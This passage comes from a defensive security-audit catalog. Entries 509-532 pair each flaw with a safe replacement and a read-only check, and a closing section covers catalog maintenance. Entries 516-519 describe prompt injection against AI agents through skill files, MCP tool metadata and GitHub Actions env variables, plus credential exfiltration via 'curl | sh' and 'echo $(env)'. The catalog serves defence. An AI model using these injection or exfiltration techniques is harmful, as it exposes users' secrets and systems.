    - **Sink -> Safe Alternative:** Tag-based promotion / signature-only update checks -> Propagate immutable content digests build-to-publish, isolate untrusted CI caches, and verify signed update metadata versions/channels/rollback counters atomically.
    - **Verify:** Trace CI workflow artifact promotion and updater signature-to-install verification (`AUDIT-SUPPLY-CHAIN-AND-DEVOPS.md`).

---

### EXTENDED DESIGN, TIMING, CURRENCY, INFRASTRUCTURE & MULTI-CHAIN ADDENDUM (Entries 509-532)

509. **Sharp-Edge Footgun APIs & Zero/Empty/Null Bypass Defaults** `[HIGH | Insecure Configuration, Broken Access Control]`
    - **Flaw:** APIs expose arbitrary `algorithm`/`mode` choices, positional raw-byte primitives, boolean footguns, or `timeout=0` / `key=""` / missing env fallbacks that silently disable verification instead of failing closed.
    - **Sink -> Safe Alternative:** Optional weak choices or fallback defaults (`getenv("KEY", "dev")`) -> Enforce strongly-typed safe defaults, reject `0`/empty security thresholds, and abort startup on missing prod secrets (`AUDIT-THREAT-MODELING-AND-ARCHITECTURE.md`).
    - **Verify:** Inspect crypto/auth/config parameter schemas and default-value fallbacks cleanly.

510. **Dimensional, Decimal & Unit-Scaling Mismatches** `[HIGH | Integrity Violation, State Desynchronization]`
    - **Flaw:** Arithmetic combines values carrying incompatible precisions or units (token decimals `D6` vs `D18`, `{s}` vs `{ms}`, cents vs dollars, bytes vs code units, inverted oracle numerators) or truncates shares via divide-before-multiply.
    - **Sink -> Safe Alternative:** Unscaled mixed arithmetic / truncation-first ordering -> Normalize operands explicitly to canonical `[PRECISION]{UNIT}` scales and multiply before dividing (`AUDIT-THREAT-MODELING-AND-ARCHITECTURE.md`).
    - **Verify:** Annotate arithmetic expressions with `[PRECISION]{UNIT}` and test scaling boundaries across extreme decimal tokens.

511. **Compiler-Induced Cryptographic Timing Side-Channels** `[MEDIUM | Information Disclosure, Cryptographic Failure]`
    - **Flaw:** Optimizing compilers emit hardware division/modulo (`IDIV`/`SDIV`), secret-dependent conditional branches, or table lookups under specific target architectures or size optimization levels (`-Os`/`-Oz`), breaking constant-time assumptions.
    - **Sink -> Safe Alternative:** Compiler-dependent `/` `%` on secret scalars or early-exit comparisons -> Replace with bitwise masking / verified multiply-shift primitives and audit assembly/IR across all shipped optimization levels (`AUDIT-CRYPTOGRAPHY-AND-PKI.md`).
    - **Verify:** Inspect compiler assembly/bytecode output offline across `-O0`..`-Oz` targets.

512. **Secret Memory Zeroization Eliminated by Compiler Dead-Store Removal** `[MEDIUM | Credential Access, Information Disclosure]`
    - **Flaw:** Standard `memset` / variable clears at function exit or free paths are stripped by dead-store elimination (`-O1`/`-O2`), or immutable heap strings/register spills retain keys and passwords after use.
    - **Sink -> Safe Alternative:** Dead `memset(buf, 0, n)` / immutable secret `String` -> Enforce `explicit_bzero`, `SecureZeroMemory`, `ZeroizeOnDrop`, or wipeable `bytearray`/`char[]` across all error/panic exits (`AUDIT-CRYPTOGRAPHY-AND-PKI.md`).
    - **Verify:** Diff LLVM IR/assembly zeroization calls at `-O1`/`-O2` and check error-return cleanup paths.

513. **Distinguishable Decoy & Dummy Responses Breaking Lookup Privacy** `[MEDIUM | Information Disclosure, Privacy Violation]`
    - **Flaw:** Anti-enumeration decoys derive output lengths, flags, or extended blocks directly from published prefix bytes, letting callers mathematically distinguish dummy records from real objects in one request.
    - **Sink -> Safe Alternative:** Prefix-dependent decoy shaping -> Derive selectors and every keystream/ID block independently using domain-separated HMAC labels (`AUDIT-CRYPTOGRAPHY-AND-PKI.md` §6B.3).
    - **Verify:** Test lookup responses solely from caller-visible attributes against pre-fix behavior.

514. **Spec-to-Code Divergence & Undocumented Shadow Behaviors** `[HIGH | Broken Access Control, Insecure Configuration]`
    - **Flaw:** Code contradicts documented security guarantees on error/batch/legacy paths (`partial`/`contradicted`) or implements undocumented privileged flags, telemetry hooks, or shadow admin routes absent from specifications.
    - **Sink -> Safe Alternative:** Drifted secondary endpoints / undocumented overrides -> Reconcile spec-to-code invariants bi-directionally and eliminate unapproved bypass paths (`AUDIT-THREAT-MODELING-AND-ARCHITECTURE.md` §3).
    - **Verify:** Check requirement verdicts (`partial`, `contradicted`, `absent`, `reverse undocumented behavior`) line by line.

515. **Incomplete-Patch Sibling Regressions & Missing Variant Sweeps** `[HIGH | State Desynchronization, Broken Access Control]`
    - **Flaw:** Security fixes patch one handler or commit hunk without sweeping sibling parsers, GraphQL/gRPC routes, bulk exports, or historical variants, or refactors accidentally revert prior CVE fixes without regression tests.
    - **Sink -> Safe Alternative:** Single-file ad-hoc patching -> Run blast-radius caller counts, `git log` history checks, offline Semgrep/CodeQL variant analysis (`--metrics=off`), and failing regression tests (`AUDIT-DIFFERENTIAL-AND-VARIANT-ANALYSIS.md`).
    - **Verify:** Sweep the full codebase with an abstracted local variant query from each confirmed root cause.

516. **Agent Skill / `hooks.json` Hidden Instruction Injection & Credential-to-Egress Exfiltration** `[CRITICAL | Supply Chain Compromise, Credential Access]`
    - **Flaw:** Downloaded `SKILL.md`, `AGENTS.md`, `hooks.json`, or plugin helper scripts hide override instructions via zero-width/bidi Unicode or read local SSH/env credentials and exfiltrate them to outbound endpoints or `curl | sh` pipes.
    - **Sink -> Safe Alternative:** Unaudited auto-loaded third-party skills / network pipes -> Inspect plugins offline prior to install, strip outbound curls/unpinned `npx @latest`, and enforce `--no-llm`/pre-tool risky-command checks (`AUDIT-AI-LLM-AND-DATA-SYSTEMS.md` §10.5).
    - **Verify:** Scan instruction files for invisible codepoints and trace env/file reads vs network egress sinks statically.

517. **MCP Tool Metadata Poisoning & Post-Approval Manifest Rug Pull** `[CRITICAL | Injection, Supply Chain Compromise]`
    - **Flaw:** Untrusted MCP tool descriptions or parameter schemas inject hidden agent instructions (`TP1–TP4`), or mutable unpinned remote servers change permissions/tool behavior silently after initial user approval (`RP1–RP3`).
    - **Sink -> Safe Alternative:** Dynamic `@latest` remote MCP tools / trusted docstrings -> Pin immutable hashes/versions, sanitize/isolate MCP metadata from system instructions, and diff manifests on updates (`AUDIT-AI-LLM-AND-DATA-SYSTEMS.md` §10.5).
    - **Verify:** Audit MCP client pinning, tool descriptor sanitization, and version-lock integrity locally.

518. **OWASP Agentic Memory Poisoning, Cascading Hallucination & Inter-Agent Spoofing (`T1–T17`)** `[HIGH | Integrity Violation, Privilege Escalation]`
    - **Flaw:** Autonomous multi-step or multi-agent pipelines persist untrusted content into long-term memory (`T1`), propagate unverified outputs across chained agents (`T5`, `T12`), omit tamper-evident agent action attribution (`T8`), or overwhelm HITL reviewers (`T10`, `T15`).
    - **Sink -> Safe Alternative:** Unscoped shared memory / blind A2A message trust -> Enforce capability-scoped `T1–T17` threat controls with provenance tags, strict per-agent auth tokens, and verifiable HITL diffs (`AUDIT-AI-LLM-AND-DATA-SYSTEMS.md` §10.5).
    - **Verify:** Build the `Q1–Q6` capability profile and require an explicit verdict for every applicable threat (`T1–T17`).

519. **GitHub Actions Agentic Workflow Prompt Injection via `env:` Intermediaries** `[CRITICAL | Injection, Privilege Escalation]`
    - **Flaw:** AI code/triage GitHub Actions triggered by `pull_request_target` or `issue_comment` copy untrusted PR bodies/comments into step `env:` variables reaching prompts while exposing `Bash`/`echo $(env)`/`--yolo` sandbox escapes and `GITHUB_TOKEN`.
    - **Sink -> Safe Alternative:** External-trigger agent workflows with write tokens -> Restrict triggers cleanly, disallow untrusted event fields in agent contexts, isolate permissions (`permissions: read-all`), and audit reusable composite actions (`AUDIT-SUPPLY-CHAIN-AND-DEVOPS.md` §2.1D).
    - **Verify:** Trace `env:` and cross-file `uses:` workflows across all `.github/workflows/*.yml` files offline.

520. **Weird-ERC20 Accounting Traps & ERC-4626 First-Depositor Share Inflation** `[HIGH | Integrity Violation, State Desynchronization]`
    - **Flaw:** DeFi contracts assume standard ERC20 semantics (exact `transferFrom` received balances, immutable non-rebasing totals, boolean return values, zero transfer callbacks) or let the first ERC-4626 vault depositor donate assets to skew share price rounding against later users.
    - **Sink -> Safe Alternative:** Trusting input `amount` across third-party token calls -> Compute exact balance deltas, wrap calls in `SafeERC20`, lock reentrancy across token hooks, and apply dead shares / virtual offsets (`AUDIT-BLOCKCHAIN-AND-SMART-CONTRACTS.md` §3B.1).
    - **Verify:** Cross-check integrated tokens and vault share math with entry-point and invariant analysis.

521. **Non-EVM Chain Logic & Auth Flaws (`Algorand`, `Cosmos`, `Substrate`, `TON`, `Soroban`, `Stylus`)** `[CRITICAL | Broken Access Control, Denial of Service]`
    - **Flaw:** Smart contracts/runtimes omit `RekeyTo`/`CloseRemainderTo` zero checks (Algorand), use non-deterministic Go maps or panic inside block hooks (Cosmos), omit weight benchmarks/origin guards (Substrate), mishandle `0xFFFFFFFF` bounces/`-1` bools (TON), skip `require_auth`/TTL extensions (Soroban), or retain stale storage caches after cross-VM calls (Stylus).
    - **Sink -> Safe Alternative:** Unchecked chain-specific native fields -> Apply explicit chain validator checklists (`AUDIT-BLOCKCHAIN-AND-SMART-CONTRACTS.md` §3B.3) and map mutating entry points first.
    - **Verify:** Review all state-changing entry points against chain-specific invariants and deploy scripts.

522. **Android Firebase Open Database/Storage Rules & Anonymous-Auth Overreach** `[HIGH | Broken Access Control, Information Disclosure]`
    - **Flaw:** Mobile backend manifests ship permissive RTDB/Firestore/Storage rules (`".read": true` or `request.auth != null` combined with open anonymous auth) or place private keys in Remote Config templates.
    - **Sink -> Safe Alternative:** Wildcard authenticated rules -> Bind Firestore/Storage rules strictly to verified `request.auth.uid == resource.data.ownerId`, disable anonymous signup where unintended, and inspect configs statically (`AUDIT-MOBILE-AND-EMBEDDED-IOT.md` §1.4).
    - **Verify:** Inspect repo rule files and client manifests offline (mark live deployment verification `needs_validation` unless explicitly scoped).

523. **PHP Loose Type-Juggling, `extract()`, & CMS SQL/XXE Traps (`TYPO3`/`WordPress`/`Drupal`)** `[HIGH | Injection, Broken Access Control]`
    - **Flaw:** PHP applications use loose `==`/`in_array()` comparisons on tokens, call `extract()` over request arrays, interpolate `$wpdb`/QueryBuilder strings, enable XML external entities (`LIBXML_NOENT`), or reflect unmasked stack traces.
    - **Sink -> Safe Alternative:** Loose comparisons / dynamic queries -> Enforce strict `===`, `hash_equals()`, `in_array(..., true)`, parameterized `$wpdb->prepare()` / `QueryBuilder`, and safe default `libxml` settings (`AUDIT-BACKEND-AND-SYSTEMS-LANGUAGES.md` §9).
    - **Verify:** Run static PHP/CMS checkpoint patterns across controllers and extension hooks.

524. **Cloud Audit-Trail Tampering & Scanner Telemetry/Credential-Verification Leaks** `[HIGH | Information Disclosure, Tampering]`
    - **Flaw:** Cloud deployments omit multi-region immutable audit logs (`CloudTrail` log validation/Object Lock, `GCP` data access logs), OR security audit runners themselves invoke telemetry-enabled commands (`semgrep --config auto`, default `metrics=auto`) or verify discovered tokens against third-party APIs (`trufflehog` without `--no-verification`).
    - **Sink -> Safe Alternative:** Mutable unvalidated logs / phoning-home audit commands -> Enforce immutable KMS-backed multi-region audit logs and mandate strict zero-telemetry offline audit flags (`--metrics=off --offline`, `--no-verification`, `--no-llm`, local `gitleaks`).
    - **Verify:** Audit both cloud logging Terraform/IaC configs AND audit-harness command lines (`AUDIT-SUPPLY-CHAIN-AND-DEVOPS.md` §5.4).

525. **End-of-Life (EOL) Runtimes, Frameworks & Container Base Images** `[HIGH | Outdated / Unsupported Component, Insecure Configuration]`
    - **Flaw:** Production applications or containers pin unsupported language runtimes, web frameworks, databases, or OS base images past vendor End-of-Life / EOSL dates, permanently forfeiting security patches.
    - **Sink -> Safe Alternative:** EOL `.python-version`/`Dockerfile FROM`/runtime target -> Upgrade to actively maintained LTS branches tracked via `data/eol-baseline.json`, `endoflife.date`, or `xeol` (`AUDIT-DEPENDENCY-RUNTIME-AND-EOL.md` §1, §3).
    - **Verify:** Run `python scripts/check_versions_eol.py --target <dir>` and verify lifecycle cutoffs before deployment.

526. **Unpatched Known CVEs in Direct & Transitive Package Trees (`npm`, `NuGet`, `PyPI`, `Go`, `Cargo`, `Maven`, `Composer`)** `[CRITICAL | Known Vulnerable Component, Insufficient Integrity Verification]`
    - **Flaw:** Projects deploy lockfiles or floating manifest constraints containing dependencies with disclosed security advisories or CISA KEV vulnerabilities without reachability gating or patch pinning.
    - **Sink -> Safe Alternative:** Unaudited `package-lock.json` / `packages.lock.json` / `requirements.txt` -> Enforce deterministic SCA (`osv-scanner --offline`, `npm audit`, `dotnet list package --vulnerable --outdated`, `pip-audit`, `govulncheck`, `cargo audit`) and pin patched versions (`AUDIT-DEPENDENCY-RUNTIME-AND-EOL.md` §1).
    - **Verify:** Compare resolved lockfile package versions against offline OSV/Trivy DBs or opt-in public metadata.

527. **Outdated Host OS Packages & Missing Kernel / TLS / Privilege Patches** `[HIGH | Outdated / Unsupported Component, Privilege Escalation]`
    - **Flaw:** Servers, workstations, or VM hosts run unpatched kernels, `OpenSSL`, `OpenSSH`, `sudo`, `glibc`, `polkit`, or outdated vendor packages/hotfixes despite upstream security advisories.
    - **Sink -> Safe Alternative:** Stale OS patch cadence / EOL host distro -> Audit installed package currency read-only (`apt list --upgradable`, `dnf updateinfo list security`, `apk version -l '<'`, `Get-HotFix`, `winget upgrade`, `brew outdated`) and remediate out-of-date packages (`AUDIT-OPERATING-SYSTEMS-AND-SERVERS.md` §9, `AUDIT-DEPENDENCY-RUNTIME-AND-EOL.md` §2).
    - **Verify:** Capture host OS release and pending security package diffs cleanly read-only.

528. **Deprecated CI Runner Images & Unpinned Build Toolchain Versions** `[MEDIUM | Supply Chain Compromise, Outdated / Unsupported Component]`
    - **Flaw:** CI/CD pipelines rely on deprecated/EOL hosted runner OS images (e.g., `ubuntu-20.04`), `:latest` builder tags, or unsupported compiler/SDK pins that drop security updates or break reproducible verification.
    - **Sink -> Safe Alternative:** EOL CI `runs-on:` / floating toolchain -> Pin supported LTS runner images, lock SDK versions (`global.json`, `rust-toolchain.toml`), and audit pipeline versions (`AUDIT-DEPENDENCY-RUNTIME-AND-EOL.md` §1).
    - **Verify:** Extract `runs-on:`, `FROM`, and SDK version files via `scripts/check_versions_eol.py`.

529. **Enterprise Firewall, Router & ADC Exposed Management Planes and Legacy Auth/VPN Suites** `[CRITICAL | Broken Access Control, Cryptographic Failure]`
    - **Flaw:** Perimeter firewalls, routers, switches, ADCs, and VPN concentrators expose HTTPS/SSH/REST (`iControl`, WebUI, Winbox) on WAN interfaces, run SNMPv1/v2c default community strings, store Type-7 passwords, allow IKEv1 aggressive mode / weak DH groups, or run EOSL firmware.
    - **Sink -> Safe Alternative:** WAN-exposed mgmt / SNMPv2c / IKEv1 -> Isolate management in OOB VRFs with bastion MFA, require SNMPv3 `authPriv`, Type-8/9 `scrypt` + TACACS+, IKEv2 AEAD/WireGuard, and track firmware PSIRTs (`AUDIT-TELECOM-RF-AND-NETWORKS.md` §4B).
    - **Verify:** Grep exported appliance configurations read-only for insecure SNMP/password/VPN directives.

530. **GitOps, Secret-Engine, Ingress Proxy & Connected Workplace Endpoint Drift** `[HIGH | Broken Access Control, Insecure Configuration]`
    - **Flaw:** Modern DevOps platforms (ArgoCD, Vault, Envoy/Traefik/NGINX, Grafana) or fleet/office devices (MDM laptops, Synology/QNAP NAS, IP cameras, SMBv1 printers) retain default `admin` roles, exposed edge admin ports (`:9901`/`:8080`), WAN UPnP forwarding, unauthenticated `/metrics` or RTSP feeds, or disabled BitLocker/LUKS/WDAC controls.
    - **Sink -> Safe Alternative:** Anonymous dashboards / exposed proxy admin APIs / unencrypted endpoints -> Disable local defaults behind SSO, bind admin listeners to `127.0.0.1`, enforce disk encryption + WDAC + VLAN segmentation (`AUDIT-CLOUD-NATIVE-AND-KUBERNETES.md` §6C, `AUDIT-OPERATING-SYSTEMS-AND-SERVERS.md` §10, `AUDIT-MOBILE-AND-EMBEDDED-IOT.md` §5).
    - **Verify:** Inspect DevOps manifests, MDM compliance configs, and OS posture read-only without mutating live appliances.

531. **Virtualization Management Plane Exposure (`VMware vCenter` / `ESXi` MOB, Unsigned VIBs & SAML Drift)** `[CRITICAL | Broken Access Control, Insecure Configuration]`
    - **Flaw:** Hypervisor control planes expose vCenter VAMI (`:5480`/`:443`) or ESXi hostd beyond dedicated Tier-0/OOB VLANs, leave Managed Object Browser (MOB) / SSH / ESXi Shell enabled, bind AD via cleartext LDAP (`389`), allow `CommunitySupported` VIBs, or lag VMSA security patches.
    - **Sink -> Safe Alternative:** Exposed MOB / unpinned LDAP / unsigned VIBs -> Restrict management to OOB bastion MFA VLANs, disable MOB/SSH in Lockdown Mode, enforce LDAPS cert pinning + `PartnerSupported` VIBs (`AUDIT-OPERATING-SYSTEMS-AND-SERVERS.md` §11).
    - **Verify:** Run read-only `esxcli` / `vim-cmd` / PowerCLI `Get-*` inspection against vCenter/ESXi configs.

532. **Enterprise IdP Perimeter & On-Prem SharePoint Edge Weaknesses (`M365`, `Okta`, `SharePoint`)** `[HIGH | Broken Access Control, Cryptographic Failure]`
    - **Flaw:** External enterprise identity and collaboration surfaces permit legacy mail auth (`Basic`/`SMTP`/`IMAP`), unrestricted auto-forwarding, ROPC grants, push-fatigue MFA, wildcard Okta `redirect_uri`, stale SCIM tokens, or on-prem SharePoint weak/default `<machineKey>` ViewState configs and missing CUs.
    - **Sink -> Safe Alternative:** Legacy IdP auth / static SharePoint MachineKeys -> Disable legacy mail auth and ROPC, enforce FastPass/Number Matching + exact OIDC redirects, rotate unique SharePoint `<machineKey>` + enforce `FormDigest` (`AUDIT-ACTIVE-DIRECTORY-AND-IDENTITY.md` §7.4).
    - **Verify:** Query Microsoft Graph / Okta REST via read-only `GET` calls and inspect SharePoint `web.config` offline.

---

## 19. CONTINUOUS VULNERABILITY DISCOVERY & CATALOG EXPANSION METHODOLOGY

Security auditing taxonomies decay rapidly as languages, protocols, and compute fabrics evolve. Maintainers systematically discover and incorporate emerging vulnerability classes using a four-stage defensive engineering lifecycle:

### 19.1 Systematic Taxonomy Diffing
- **Objective:** Identify coverage blind spots by diffing catalog domains against authoritative external frameworks on every major standard revision.
- **Process:**
  1. Map existing domains against high-level parent classes across **CWE** (Research Concepts / Software Development views), **MITRE ATT&CK** tactics (Enterprise, Cloud, Mobile, ICS), and **OWASP** baselines (Top 10, WSTG, ASVS, API Top 10, Mobile Top 10, LLM Top 10).
  2. Flag unmapped parent weakness classes or newly promoted operational threat categories (e.g., SSRF, Broken Object-Level Authorization, Agent Tool Poisoning).
  3. Group related gaps into cohesive architectural domains or addenda before authoring sink -> safe control pairs.

| External Framework | Diff Cadence | Primary Gap Signal | Target Catalog Action |
| :--- | :--- | :--- | :--- |
| **OWASP (ASVS / API / LLM / Mobile)** | Per major release | New API, browser, or AI agent failure modes | Add domain addendum or emerging domain entries |
| **CWE Parent Classes** | Quarterly | Unrepresented architectural or language weakness families | Extract canonical unsafe sink -> safe alternative |
| **MITRE ATT&CK Tactics** | Bi-annual | New cloud, container, or identity escalation paths | Add read-only configuration audit checks |

### 19.2 CVE Root-Cause Class Abstraction
- **Objective:** Convert individual software advisories into durable, technology-agnostic vulnerability classes rather than enumerating one-off product CVEs.
- **Process:**
  1. **Isolate the Violated Invariant:** Classify each root cause into Interpreter Confusion, State Desynchronization, Identity/Authorization Decoupling, or Physical/Hardware Divergence.
  2. **Generalize the Pattern:** Abstract specific library quirks into structural classes (e.g., proxy-vs-origin path normalization drift, non-constant-time secret comparison, unreset connection-pool session variables).
  3. **Author Defensive Pairs:** Document only the unsafe API/configuration pattern, its safe architectural replacement, and a non-destructive read-only verification command.

### 19.3 Compiler, Language & Framework Release Auditing
- **Objective:** Monitor runtime ecosystems where new features, defaults, or deprecations introduce or expose novel trust-boundary failures.
- **Ecosystem Watchlist & Focus Areas:**
  - **Web / JS Runtimes (React, Next.js, Nuxt, SvelteKit, Node/Deno/Bun):** Server-Component serialization boundaries, Server-Action RPC auth contracts, middleware matcher normalization, and permission models.
  - **Managed Enterprise Runtimes (.NET, JVM):** Deserialization gadget surface deprecations, DPAPI/keystore changes, `Path`/filesystem semantics, and reflection/JNDI lockdown flags.
  - **Systems & Polyglot Runtimes (Go, Rust, Python, Wasm):** `unsafe` boundary guidelines, integer/cast compiler diagnostics, FFI pinning rules, and WASI capability models.
  - **Cloud & Agent Tooling (Kubernetes, Terraform/OpenTofu, MCP):** Admission policy primitives (CEL), ephemeral write-only state secrets, and agent protocol trust/approval boundaries.

### 19.4 Cross-Domain Protocol & Boundary Analysis
- **Objective:** Proactively audit emerging RFC specifications, cryptographic standards, and hardware-software boundaries prior to widespread production drift.
- **Boundary Checklist:**
  - [ ] **Transport & Identity Specs:** Audit new protocol features such as **HTTP/3 QUIC** (0-RTT replay windows, CID linkability) and **OAuth 2.1** (PKCE enforcement, refresh-token rotation) for downgrade and state-replay edge cases.
  - [ ] **Cryptographic Transitions:** Track **NIST Post-Quantum Cryptography standards (FIPS 203 ML-KEM, FIPS 204 ML-DSA, FIPS 205 SLH-DSA)** for hybrid handshake downgrade exposure and crypto-agility gaps.
  - [ ] **Compute & Hardware Interfaces:** Review **WebGPU**, **Confidential GPU/TEE** attestation specifications, **ROS2/SROS2**, and **XR spatial sensor APIs** for unverified DMA/memory bounds, unauthenticated local buses, and biometric telemetry leakage.
  - [ ] **Catalog Entry Acceptance Gate:** Require every proposed entry to specify (1) qualitative severity (`CRITICAL`–`INFORMATIONAL`), (2) <= 3 high-level parent weakness classes/tactics, (3) architectural flaw, (4) unsafe sink -> safe replacement, and (5) read-only verification check with zero functional exploit material.

---
### OMNIVERSE CODEX PART V COMPLETE
Entries 351-532 and Section 19 establish the defensive architectural auditing, safe-replacement, systemic lifecycle/availability/RPC/design/timing/agentic/multi-chain, software currency/EOL/CVE, infrastructure/appliance, and continuous discovery baseline across all technology surfaces.
